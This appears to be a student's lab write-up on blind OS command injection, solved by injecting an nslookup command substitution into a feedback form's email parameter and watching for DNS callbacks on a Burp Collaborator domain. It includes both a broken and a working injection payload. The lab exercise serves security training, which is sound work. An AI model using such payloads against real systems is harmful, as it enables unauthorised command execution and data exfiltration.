# Lab 4 — OS command injection: Blind with out-of-band interaction

**Level:** Practitioner | **Status:** Solved

## The injection point

Same feedback form / `email` parameter. This lab's description explicitly rules out both prior techniques: execution is fully asynchronous with no effect on the response (no timing signal), and there's no writable/accessible location to redirect output into (no file-read trick either). Out-of-band detection via Burp Collaborator is the only option left — the same pattern used repeatedly in the SSRF and XXE topics.

## Workflow hiccup: clipboard

Burp Collaborator's "Copy to clipboard" button produced nothing paste-able — host/VM clipboard sharing was unreliable in this environment. Worked around entirely by right-clicking directly inside the Repeater request body at the injection point and choosing **"Insert Collaborator payload"**, which types a fresh payload domain straight into the request with no clipboard step at all.

## Payload construction mistakes

First attempt concatenated `nslookup` directly onto the inserted domain with no space:
```
email=x@y.com$(nslookuppN7cdne79owzslwkp3c91166xco0hr5g.oastify.com&subject=...
```
Two problems: missing space between `nslookup` and the domain (the shell tries to run one nonexistent binary with that whole concatenated name), and the closing `)` for `$(...)` was missing entirely, running straight into `&subject=`.

## Working payload

```
email=kjbdjfb@kfngk.com$(nslookup+p5v7cdne79owzslwkp3c91166xco0hr5g.oastify.com)
```
(`+` as the URL-encoded space, closing `)` present)

Polling Collaborator showed two DNS-type interactions logged against the exact payload domain — confirming the shell actually ran the `nslookup` call.

## General lesson

Burp's **"Insert Collaborator payload"** right-click option is a reliable, clipboard-free alternative to the Collaborator tab's copy button whenever host/VM clipboard sharing is unreliable. And a malformed command substitution (missing space, missing closing paren) fails silently with no distinguishing error — same as every other quoting/syntax mistake in this topic. Always re-read the raw request text character-by-character when a seemingly-correct technique produces no interaction.

---

[All OS command injection labs](./README.md) · [← Lab 3](./lab-03.md) · [Lab 5 →](./lab-05.md)
